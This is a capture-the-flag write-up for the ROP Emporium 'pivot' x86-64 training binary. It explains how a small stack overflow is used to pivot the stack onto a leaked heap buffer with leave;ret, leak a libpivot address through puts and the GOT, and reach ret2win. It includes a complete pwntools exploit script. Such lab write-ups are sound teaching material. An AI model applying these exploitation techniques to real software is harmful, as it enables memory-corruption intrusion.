# ROP Emporium — `pivot`  (x86-64) Writeup

## Overview

| Item | Detail |
|---|---|
| Binary | `pivot` — x86-64, not stripped, no PIE |
| Library | `libpivot.so` — PIE, contains `ret2win()` |
| Goal | Overflow a small stack buffer, **pivot** the stack onto a bigger,
controllable buffer, then build the real ROP chain there to leak a libpivot
address and jump to `ret2win()` |

![checksec / binary info](.assets/01.png)

## The Bug

`pwnme()` does two reads:

1. A big read (`0x100` bytes) into a **heap** buffer, and it prints back the
   address of that buffer (`"..to pivot: 0x..."`) — this is our leak.

2. A small read (`0x40` bytes) into a **32-byte stack buffer** — this is the
   actual overflow, but it's far too small to fit a useful ROP chain.

So the stack overflow alone can't do much. The heap buffer from step 1,
however, is large and fully attacker-controlled. The trick is to **pivot**
execution so the CPU starts reading its "stack" from that heap buffer
instead of the real stack.

![pwnme disassembly](.assets/02.png)
![](.assets/03.png)

## What Is Stack Pivoting?

Normally ROP gadgets are chained by `ret` popping the next gadget address off
the **real** stack. If our controllable data lives somewhere else (like a
heap buffer), we can redirect `rsp` to point there instead — after that,
every `ret` continues the chain from our heap buffer, which has plenty of
room for a full multi-step exploit.

There are three classic ways to move `rsp` (as explained on the CyberNote
pivoting page):

1. **`pop rsp ; ret`** — pop a stack address straight out of a controlled
   register/stack slot directly into `rsp`. Simple and direct, but this
   binary doesn't happen to have this exact gadget.
2. **`xchg reg, rsp ; ret`** — load the target address into some register
   first (e.g. via `pop rax ; ret`), then swap it into `rsp` with an
   `xchg`. This binary *does* have `pop rax ; ret` and `xchg rax, rsp ; ret`
   gadgets available.
3. **`leave ; ret`** — equivalent to `mov rsp, rbp` followed by `pop rbp`.
   If we can control what `rbp` points to (which we can, via the small stack
   overflow), a single `leave; ret` moves `rsp` onto our heap buffer.

![leak pivot](.assets/05.png)
![gadget list](.assets/04.png)

Even though gadgets exist for the first two methods, **we're using method 3
(`leave; ret`)** for this challenge. It's the natural fit here: `pwnme()`
already ends in its own `leave; ret`, and the small overflow lets us control
`rbp` directly — so we get the pivot "for free" without needing an extra
`xchg` gadget or a `pop rsp` gadget we don't have.

## Exploit Plan

1. **Leak stage:** send the ROP chain for stage 1 into the heap buffer
   (leaked address), containing:
   - call `foothold_function()` (resolves its own GOT entry)
   - `pop rdi; ret` gadget + GOT address of `foothold_function`
   - `puts@plt` → leaks the real address of `foothold_function` in
     `libpivot.so`
   - jump back to `main()` to get a second shot at the vulnerable input

  
 ![leak foothold_function real adress](.assets/06.png)   
2. **Pivot stage:** fill the 32-byte stack buffer with junk, overwrite the
   saved `rbp` with the **heap buffer address** (our leak), then overwrite
   the return address with `leave; ret`. When `pwnme()` returns, `leave`
   copies our fake `rbp` into `rsp`, and `ret` starts executing the chain we
   planted on the heap.

3. **Win stage:** using the leaked `foothold_function` address, compute
   `ret2win()`'s real address (fixed offset inside `libpivot.so`), then send
   a second heap-buffer chain that just jumps straight to `ret2win()`.

![successful exploit run / flag](.assets/07.png)

## Exploit Script (`solve.py`)

```python
from pwn import *

binary = './pivot'
elf = context.binary = ELF(binary)

LEAVE_RET = 0x4008ef   # leave ; ret
POP_RDI   = 0x400a33   # pop rdi ; ret
RET       = 0x4006b6   # ret
lib_pivot = ELF('./libpivot.so')

def leak_pivot():
    p.recvuntil(b"to pivot:")
    return int(p.recvline().strip(), 16)

def smash(leaked_buff):
    payload = b'A' * 32
    payload += p64(leaked_buff)
    payload += p64(LEAVE_RET)
    payload += p64(RET)
    return payload

p = process()

# Stage 1: leak foothold_function's real address
leaked_buff = leak_pivot()
payload1 = flat(
    0,
    elf.symbols['foothold_function'],
    POP_RDI,
    elf.got['foothold_function'],
    elf.plt['puts'],
    elf.symbols['main']
)
p.recvuntil(b">")
p.sendline(payload1)
p.recvuntil(b"smash\n>")
p.sendline(smash(leaked_buff))

leaked_foothold = u64(p.recvline().rstrip(b'\n').ljust(8, b'\x00'))
ret2win = leaked_foothold - lib_pivot.symbols['foothold_function'] + lib_pivot.symbols['ret2win']

# Stage 2: pivot again, jump straight to ret2win
leaked_buff = leak_pivot()
payload3 = flat(0, ret2win)
p.recvuntil(b">")
p.sendline(payload3)
p.recvuntil(b"smash\n>")
p.sendline(smash(leaked_buff))

p.interactive()
```

## Result

Running the exploit leaks the `libpivot.so` base, resolves `ret2win()`, pivots
the stack onto the heap twice, and finally prints the flag.
